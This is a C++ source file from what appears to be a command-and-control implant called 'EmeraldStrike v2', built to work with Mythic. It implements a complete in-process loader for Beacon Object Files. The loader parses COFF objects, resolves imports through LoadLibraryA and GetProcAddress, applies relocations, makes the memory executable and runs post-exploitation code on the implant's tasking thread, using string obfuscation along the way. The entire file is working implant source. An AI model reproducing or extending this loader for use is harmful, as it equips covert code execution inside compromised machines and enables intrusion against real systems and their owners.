// EmeraldStrike v2 — classic COFF BOF loader (src/bof/coff_loader.cc, P3 W-A)
//
// Links and executes a single x64 COFF object (classic BOF, bof-vs template
// contract) in-process on the tasking thread:
//
//   parse COFF header/sections/symbols/string table
//   -> allocate the linked image RW (es_malloc, instance heap)
//   -> copy section data (SizeOfRawData bytes; max(VirtualSize, raw) sized
//      so .bss gets its zero pages)
//   -> resolve external symbols into an internal slot table appended to
//      the image (symbol class (a) Beacon*/toWideChar -> bof_api.cc
//      callbacks; (b) MODULE$Function -> split at '$', LoadLibraryA +
//      GetProcAddress; documented-unimplemented imports -> failure stub)
//   -> apply AMD64 relocations (boflint set: ADDR64, ADDR64NB, REL32,
//      REL32_1..REL32_5; anything else fails naming the type)
//   -> VirtualProtect RX  (ZERO RWX at every instant: RW while linking,
//      RX at call)
//   -> call go(packedArgs, len)
//   -> es_free the image
//
// Manual byte-level parsing throughout (no COFF struct includes): the
// v1-era struct-packing misreads are a proven failure class here (see the
// cmd_migrate SizeOfOptionalHeader note), and -fpack-struct=8 makes any
// included COFF struct a packing hazard. Symbol/relocation records are
// read directly out of the wire buffer — no large stack frames (the
// >4KB-frame chkstk trap), the only stack arrays are the 96-entry section
// offset table and bounded name buffers.
//
// Failure reporting mirrors cmd_migrate: step + GLE appended to the task
// response with is_error set.

#include "config.h"
#ifdef INCLUDE_CMD_INLINE_EXECUTE

#include "bof_loader.h"

// ── COFF object layout (manual offsets, little-endian) ───────────────────────
#define COFF_HDR_SIZE      20
#define COFF_SEC_HDR_SIZE  40
#define COFF_SYM_SIZE      18
#define COFF_RELOC_SIZE    10
#define COFF_MACHINE_AMD64 0x8664
#define COFF_MAX_SECTIONS  96

// IMAGE_SYM_CLASS_* we classify
#define SYM_CLASS_WEAK     105

// IMAGE_REL_AMD64_* (the boflint-supported set; others = loader error)
#define REL_AMD64_ADDR64    1
#define REL_AMD64_ADDR32NB  3
#define REL_AMD64_REL32     4
#define REL_AMD64_REL32_1   5
#define REL_AMD64_REL32_2   6
#define REL_AMD64_REL32_3   7
#define REL_AMD64_REL32_4   8
#define REL_AMD64_REL32_5   9

// Step codes (failure report)
#define STEP_ALLOC     1
#define STEP_HEADER    2
#define STEP_SECTION   3
#define STEP_SYMBOLS   4
#define STEP_RESOLVE   5
#define STEP_RELOC     6
#define STEP_PROTECT   7
#define STEP_ENTRY     8

static WORD _r16(const BYTE* p) {
    return (WORD)((WORD)p[0] | ((WORD)p[1] << 8));
}

static DWORD _r32(const BYTE* p) {
    return (DWORD)p[0] | ((DWORD)p[1] << 8) | ((DWORD)p[2] << 16) | ((DWORD)p[3] << 24);
}

// No-CRT decimal append (cmd_migrate pattern).
static char* _append_u32(char* p, DWORD v) {
    char tmp[16];
    int ti = 0;
    if (v == 0) { *p++ = '0'; return p; }
    while (v > 0) { tmp[ti++] = (char)('0' + (v % 10)); v /= 10; }
    for (int j = ti - 1; j >= 0; j--) *p++ = tmp[j];
    return p;
}

static VOID _append_str(char** p, const char* s) {
    while (*s) *(*p)++ = *s++;
}

static const char* _step_name(DWORD step) {
    switch (step) {
        case STEP_ALLOC:    return XSTR("image allocation");
        case STEP_HEADER:   return XSTR("header validation");
        case STEP_SECTION:  return XSTR("section table");
        case STEP_SYMBOLS:  return XSTR("symbol table");
        case STEP_RESOLVE:  return XSTR("symbol resolution");
        case STEP_RELOC:    return XSTR("relocation");
        case STEP_PROTECT:  return XSTR("VirtualProtect");
        case STEP_ENTRY:    return XSTR("entry lookup");
        default:            return XSTR("unknown");
    }
}

// Bounded copy of a NUL-terminated string into out (always NUL-terminated).
static VOID _copy_bounded(char* out, DWORD cap, const char* src, DWORD len) {
    DWORD i = 0;
    if (cap == 0) return;
    if (len > cap - 1) len = cap - 1;
    for (; i < len; i++) out[i] = src[i];
    out[i] = 0;
}

// Fetch a COFF symbol name into out (handles inline 8-byte names and
// string-table offsets). Returns FALSE on out-of-bounds.
static BOOL _sym_name(const BYTE* coff, DWORD coff_len, const BYTE* sym,
                      DWORD strtab_off, char* out, DWORD cap) {
    if ((DWORD)(sym - coff) + 8 > coff_len) return FALSE;
    if (sym[0] || sym[1] || sym[2] || sym[3]) {
        // inline 8-byte name (may not be NUL-terminated)
        DWORD n = 0;
        while (n < 8 && sym[n]) n++;
        _copy_bounded(out, cap, (const char*)sym, n);
        return TRUE;
    }
    DWORD off = _r32(sym + 4);
    if (off < 4) return FALSE;                       // offset starts at 4
    if (strtab_off + off >= coff_len) return FALSE;
    const char* s = (const char*)(coff + strtab_off + off);
    DWORD n = 0;
    while (n < coff_len - (strtab_off + off) && s[n]) n++;
    if (n == 0) return FALSE;
    _copy_bounded(out, cap, s, n);
    return TRUE;
}

// Append the loader failure message: step name, optional detail string
// (symbol name / reloc type context), GLE.
static VOID _bof_fail(PINSTANCE inst, PPACKAGE response, DWORD step,
                      const char* detail, DWORD gle) {
    char errbuf[224] = {0};
    char* p = errbuf;
    _append_str(&p, "inline_execute failed at step ");
    p = _append_u32(p, step);
    _append_str(&p, " (");
    _append_str(&p, _step_name(step));
    if (detail && detail[0]) {
        _append_str(&p, ": ");
        _copy_bounded(p, 96, detail, es_strlen(detail));
        while (*p) p++;
    }
    _append_str(&p, "), GLE=");
    p = _append_u32(p, gle);
    package_add_string(inst, response, errbuf);
    response->is_error = TRUE;
}

DWORD bof_execute_coff(PINSTANCE inst, BYTE* coff, DWORD coff_len,
                       BYTE* packed_args, DWORD packed_len,
                       PPACKAGE response) {
    // All declarations up front: the fail path frees and reports (cmd_migrate
    // discipline), C++ forbids jumping over initialized locals.
    DWORD  step = STEP_HEADER;
    DWORD  gle = 0;
    BYTE*  image = NULL;
    BYTE*  ext_meta = NULL;
    DWORD  n_ext = 0;
    DWORD  slots_off = 0;
    DWORD  sec_off[COFF_MAX_SECTIONS];
    DWORD  sec_size[COFF_MAX_SECTIONS];
    BOOL   have_entry = FALSE;
    PVOID  entry_addr = NULL;
    char   name[160];

    // ── Header validation (step 2) ──
    if (coff_len < COFF_HDR_SIZE) {
        _bof_fail(inst, response, STEP_HEADER, "truncated COFF header", 0);
        return STEP_HEADER;
    }
    WORD machine   = _r16(coff);
    WORD nsec      = _r16(coff + 2);
    DWORD symtab   = _r32(coff + 8);
    DWORD nsyms    = _r32(coff + 12);
    WORD opt_size  = _r16(coff + 16);

    if (machine != COFF_MACHINE_AMD64 || opt_size != 0) {
        _bof_fail(inst, response, STEP_HEADER,
                  "not a valid x64 COFF object (machine/opt header mismatch)", 0);
        return STEP_HEADER;
    }
    if (nsec == 0 || nsec > COFF_MAX_SECTIONS) {
        _bof_fail(inst, response, STEP_HEADER, "section count out of range", 0);
        return STEP_HEADER;
    }

    // ── Section table validation + image layout (step 3) ──
    if ((DWORD)COFF_HDR_SIZE + (DWORD)nsec * COFF_SEC_HDR_SIZE > coff_len) {
        _bof_fail(inst, response, STEP_SECTION, "truncated section table", 0);
        return STEP_SECTION;
    }
    const BYTE* sect = coff + COFF_HDR_SIZE;
    DWORD image_size = 0;
    for (WORD i = 0; i < nsec; i++) {
        const BYTE* s = sect + (DWORD)i * COFF_SEC_HDR_SIZE;
        DWORD vsize  = _r32(s + 8);    // VirtualSize (objects: data size)
        DWORD rawsz  = _r32(s + 16);  // SizeOfRawData
        DWORD rawptr = _r32(s + 20);
        DWORD mem    = vsize > rawsz ? vsize : rawsz;   // .bss has rawsz 0
        sec_size[i] = mem;
        if (rawsz && rawptr + rawsz > coff_len) {
            step = STEP_SECTION;
            es_memcpy(name, (PVOID)"section raw data out of bounds", 31);
            name[31] = 0;
            _bof_fail(inst, response, step, name, 0);
            return step;
        }
        sec_off[i] = (image_size + 15) & ~15u;
        image_size = sec_off[i] + mem;
    }
    image_size = (image_size + 15) & ~15u;

    // ── Symbol/string table validation (step 4) ──
    DWORD strtab_off = 0;
    if (symtab == 0) {
        // no symbol table: no entry, no imports - fail at entry lookup later,
        // but classify now so the error names the real problem
        _bof_fail(inst, response, STEP_SYMBOLS, "COFF has no symbol table", 0);
        return STEP_SYMBOLS;
    }
    if (symtab + nsyms * COFF_SYM_SIZE + 4 > coff_len) {
        _bof_fail(inst, response, STEP_SYMBOLS, "truncated symbol/string table", 0);
        return STEP_SYMBOLS;
    }
    strtab_off = symtab + nsyms * COFF_SYM_SIZE;
    if (strtab_off + 4 > coff_len) {
        _bof_fail(inst, response, STEP_SYMBOLS, "missing string table", 0);
        return STEP_SYMBOLS;
    }

    // ── Count externals (sn == 0, non-weak; weak resolves through its tag) ──
    const BYTE* symtab_ptr = coff + symtab;
    for (DWORD i = 0; i < nsyms; ) {
        const BYTE* sym = symtab_ptr + i * COFF_SYM_SIZE;
        SHORT sn  = (SHORT)_r16(sym + 12);
        BYTE  cls = sym[16];
        if (sn == 0 && cls != SYM_CLASS_WEAK) n_ext++;
        i += 1 + sym[17];
        if (i > nsyms) {   // corrupt aux chain
            _bof_fail(inst, response, STEP_SYMBOLS, "corrupt auxiliary symbol chain", 0);
            return STEP_SYMBOLS;
        }
    }

    // ── Image allocation RW (step 1) ──
    slots_off = image_size;
    image_size = (image_size + 7) & ~7u;
    DWORD total = image_size + n_ext * 8;
    image = (BYTE*)es_malloc(inst, (SIZE_T)total);
    if (!image) {
        _bof_fail(inst, response, STEP_ALLOC, "es_malloc failed", 0);
        return STEP_ALLOC;
    }
    ext_meta = (BYTE*)es_malloc(inst, n_ext ? (SIZE_T)n_ext : 1);
    if (!ext_meta) {
        es_free(inst, image);
        _bof_fail(inst, response, STEP_ALLOC, "ext table allocation failed", 0);
        return STEP_ALLOC;
    }

    // ── Copy section contents (RW phase) ──
    for (WORD i = 0; i < nsec; i++) {
        const BYTE* s = sect + (DWORD)i * COFF_SEC_HDR_SIZE;
        DWORD rawsz  = _r32(s + 16);
        DWORD rawptr = _r32(s + 20);
        if (!rawsz || !rawptr) continue;   // .bss etc: zeroed by es_malloc
        es_memcpy(image + sec_off[i], coff + rawptr, (SIZE_T)rawsz);
    }

    // ── Resolve externals into slot table (step 5) ──
    DWORD ext_idx = 0;
    for (DWORD i = 0; i < nsyms; ) {
        const BYTE* sym = symtab_ptr + i * COFF_SYM_SIZE;
        SHORT sn  = (SHORT)_r16(sym + 12);
        BYTE  cls = sym[16];
        if (sn != 0 || cls == SYM_CLASS_WEAK) {
            i += 1 + sym[17];
            continue;
        }

        if (!_sym_name(coff, coff_len, sym, strtab_off, name, sizeof(name))) {
            step = STEP_RESOLVE;
            goto resolve_fail_badname;
        }

        {
            // strip the __imp_ prefix (dllimport semantics: the symbol is a
            // pointer SLOT holding the target address; a direct reference
            // without __imp_ means the target address itself)
            BOOL imp = (name[0]=='_' && name[1]=='_' && name[2]=='i' &&
                        name[3]=='m' && name[4]=='p' && name[5]=='_' && name[6]);
            const char* core = name + (imp ? 6 : 0);

            PVOID target = NULL;
            BOOL has_dollar = FALSE;
            for (const char* c = core; *c; c++) { if (*c == '$') { has_dollar = TRUE; break; } }

            if (has_dollar) {
                // class (b): MODULE$Function -> LoadLibraryA + GetProcAddress
                char modname[72];
                const char* dollar = core;
                while (*dollar && *dollar != '$') dollar++;
                DWORD mlen = (DWORD)(dollar - core);
                _copy_bounded(modname, sizeof(modname), core, mlen);
                if (modname[0] == 0 || !dollar[0]) {
                    step = STEP_RESOLVE;
                    goto resolve_fail_name;
                }
                // "<module>.dll" stack build (dynamic name: no XSTR needed)
                char modstr[80];
                es_memcpy(modstr, modname, es_strlen(modname) + 1);
                char* mtail = modstr + es_strlen(modname);
                es_memcpy(mtail, (PVOID)".dll", 5);
                const char* fname = dollar + 1;
                if (!fname[0]) {
                    step = STEP_RESOLVE;
                    goto resolve_fail_name;
                }
                HMODULE hm = inst->Win32.LoadLibraryA
                    ? inst->Win32.LoadLibraryA(modstr) : NULL;
                if (!hm) {
                    step = STEP_RESOLVE;
                    goto resolve_fail_name_gle;
                }
                target = (PVOID)(inst->Win32.GetProcAddress
                    ? inst->Win32.GetProcAddress(hm, fname) : NULL);
                if (!target) {
                    step = STEP_RESOLVE;
                    goto resolve_fail_name_gle;
                }
            } else {
                // class (a): Beacon*/toWideChar callbacks, CRT thunks, or
                // documented-unimplemented stubs
                target = bof_api_resolve(core);
                if (!target) {
                    step = STEP_RESOLVE;
                    goto resolve_fail_name;
                }
            }

            // slot k holds the resolved pointer; __imp_ references point at
            // the slot, direct references dereference to the target
            *(PVOID*)(image + slots_off + ext_idx * 8) = target;
            ext_meta[ext_idx] = imp ? 1 : 0;
            ext_idx++;
        }
        i += 1 + sym[17];
        continue;

    resolve_fail_badname:
        es_memcpy(name, (PVOID)"<unreadable symbol name>", 25);
        name[25] = 0;
        // fallthrough
    resolve_fail_name_gle:
        gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
        _bof_fail(inst, response, step, name, gle);
        es_free(inst, ext_meta);
        es_free(inst, image);
        return step;
    resolve_fail_name:
        _bof_fail(inst, response, step, name, 0);
        es_free(inst, ext_meta);
        es_free(inst, image);
        return step;
    }

    // ── Apply relocations (step 6) ──
    // NOTE: the NumberOfRelocations == 0xFFFF extended-count form (relocs
    // stored in the first entry's VirtualAddress) is not handled - classic
    // BOF objects never carry 65k+ relocations per section; the bounds
    // check below rejects such tables instead of misreading them.
    for (WORD i = 0; i < nsec; i++) {
        const BYTE* s = sect + (DWORD)i * COFF_SEC_HDR_SIZE;
        DWORD relptr = _r32(s + 24);
        DWORD nrel   = _r16(s + 32);
        if (!nrel || !relptr) continue;
        if (relptr + nrel * COFF_RELOC_SIZE > coff_len) {
            step = STEP_RELOC;
            es_memcpy(name, (PVOID)"relocation table out of bounds", 31);
            name[31] = 0;
            _bof_fail(inst, response, step, name, 0);
            goto cleanup_fail;
        }
        for (DWORD r = 0; r < nrel; r++) {
            const BYTE* rel = coff + relptr + r * COFF_RELOC_SIZE;
            DWORD  rva   = _r32(rel);
            DWORD  sidx  = _r32(rel + 4);
            WORD   rtype = _r16(rel + 8);
            // declarations precede every goto in this scope (C++ forbids
            // jumping over initialized locals)
            PVOID sym_addr = NULL;
            BYTE* P = NULL;

            if (rva + 4 > sec_size[i] || sidx >= nsyms) {
                step = STEP_RELOC;
                es_memcpy(name, (PVOID)"relocation out of bounds", 26);
                name[26] = 0;
                _bof_fail(inst, response, step, name, 0);
                goto cleanup_fail;
            }

            // resolve symbol address (weak externals follow their tag index)
            {
                const BYTE* sym = symtab_ptr + sidx * COFF_SYM_SIZE;
                BYTE cls = sym[16];
                if (cls == SYM_CLASS_WEAK && sidx + 1 < nsyms) {
                    DWORD tag = _r32(sym + COFF_SYM_SIZE);   // aux record TagIndex
                    if (tag >= nsyms) {
                        step = STEP_RELOC;
                        goto reloc_bad_sym;
                    }
                    sidx = tag;
                    sym = symtab_ptr + sidx * COFF_SYM_SIZE;
                }

                {
                    SHORT sn = (SHORT)_r16(sym + 12);
                    if (sn == -1) {
                        sym_addr = (PVOID)(ULONG_PTR)_r32(sym + 8);   // absolute
                    } else if (sn >= 1) {
                        if (sn > nsec) {
                            step = STEP_RELOC;
                            goto reloc_bad_sym;
                        }
                        sym_addr = image + sec_off[sn - 1] + _r32(sym + 8);
                    } else {
                        // external: locate its slot by recounting externals
                        // (linear scan; symbol tables are small)
                        DWORD k = 0;
                        for (DWORD j = 0; j < sidx; ) {
                            const BYTE* sj = symtab_ptr + j * COFF_SYM_SIZE;
                            SHORT snj = (SHORT)_r16(sj + 12);
                            if (snj == 0 && sj[16] != SYM_CLASS_WEAK) k++;
                            j += 1 + sj[17];
                        }
                        if (k >= n_ext) {
                            step = STEP_RELOC;
                            goto reloc_bad_sym;
                        }
                        PVOID slot = *(PVOID*)(image + slots_off + k * 8);
                        sym_addr = ext_meta[k] ? (PVOID)(image + slots_off + k * 8) : slot;
                    }
                }
            }

            // apply fixup at P (post-fixup reference point per AMD64 type)
            P = image + sec_off[i] + rva;
            switch (rtype) {
                case REL_AMD64_ADDR64:
                    if (rva + 8 > sec_size[i]) {
                        step = STEP_RELOC;
                        goto reloc_bad_sym;
                    }
                    *(ULONG_PTR*)P = (ULONG_PTR)sym_addr + *(ULONG_PTR*)P;
                    break;
                case REL_AMD64_ADDR32NB:
                    *(DWORD*)P = (DWORD)((ULONG_PTR)sym_addr - (ULONG_PTR)image) + *(DWORD*)P;
                    break;
                case REL_AMD64_REL32:
                case REL_AMD64_REL32_1:
                case REL_AMD64_REL32_2:
                case REL_AMD64_REL32_3:
                case REL_AMD64_REL32_4:
                case REL_AMD64_REL32_5: {
                    // REL32_N: base = P + 4 - N (N = type - REL32)
                    LONG n = (LONG)(rtype - REL_AMD64_REL32);
                    LONG a = *(LONG*)P;   // addend embedded at the fixup site
                    *(LONG*)P = (LONG)((LONG_PTR)sym_addr -
                                       ((LONG_PTR)P + 4 - n)) + a;
                    break;
                }
                default: {
                    step = STEP_RELOC;
                    char tb[48];
                    char* tp = tb;
                    _append_str(&tp, "unsupported relocation type ");
                    tp = _append_u32(tp, rtype);
                    *tp = 0;
                    _bof_fail(inst, response, step, tb, 0);
                    goto cleanup_fail;
                }
            }
            continue;

        reloc_bad_sym:
            _bof_fail(inst, response, step, XSTR("bad relocation symbol"), 0);
            goto cleanup_fail;
        }
    }

    // ── Flip RX (step 7) — zero RWX: never writable after this ──
    {
        DWORD old_protect = 0;
        if (!inst->Win32.VirtualProtect ||
            !inst->Win32.VirtualProtect(image, (SIZE_T)total,
                                        PAGE_EXECUTE_READ, &old_protect)) {
            gle = inst->Win32.GetLastError ? inst->Win32.GetLastError() : 0;
            _bof_fail(inst, response, STEP_PROTECT, NULL, gle);
            goto cleanup_fail;
        }
    }

    // ── Entry lookup: exact symbol "go" (accept the "_go" alias the Mythic
    //    side documents in inline_execute.py's entrypoint validation) ──
    for (DWORD i = 0; i < nsyms; ) {
        const BYTE* sym = symtab_ptr + i * COFF_SYM_SIZE;
        SHORT sn = (SHORT)_r16(sym + 12);
        if (sn >= 1) {
            if (_sym_name(coff, coff_len, sym, strtab_off, name, sizeof(name)) &&
                (es_strcmp(name, XSTR("go")) == 0 || es_strcmp(name, XSTR("_go")) == 0)) {
                entry_addr = (PVOID)(image + sec_off[sn - 1] + _r32(sym + 8));
                have_entry = TRUE;
            }
        }
        i += 1 + sym[17];
    }
    if (!have_entry) {
        _bof_fail(inst, response, STEP_ENTRY, XSTR("entry symbol 'go' not found"), 0);
        goto cleanup_fail;
    }

    // ── Execute on the tasking thread: go(packedArgs, len) ──
    {
        typedef VOID (*BOF_ENTRY)(char* args, int len);
        BOF_ENTRY go_fn = (BOF_ENTRY)entry_addr;
        go_fn((char*)packed_args, (int)packed_len);
    }

    es_free(inst, ext_meta);
    // The image pages are RX since the pre-go() flip; HeapFree writes
    // free-list links INTO the freed block, so freeing RX memory faults
    // inside RtlFreeHeap (proven live: the gate crashed at
    // RtlFreeHeap+0x1a9 writing the image). Flip back to RW first - the
    // image is dead data once go() returned, so zero-RWX semantics hold:
    // RX only while the BOF code could execute.
    {
        DWORD old_protect = 0;
        if (inst->Win32.VirtualProtect)
            inst->Win32.VirtualProtect(image, (SIZE_T)total,
                                       PAGE_READWRITE, &old_protect);
    }
    es_free(inst, image);
    return 0;

cleanup_fail:
    es_free(inst, ext_meta);
    es_free(inst, image);
    return step;
}

#endif // INCLUDE_CMD_INLINE_EXECUTE
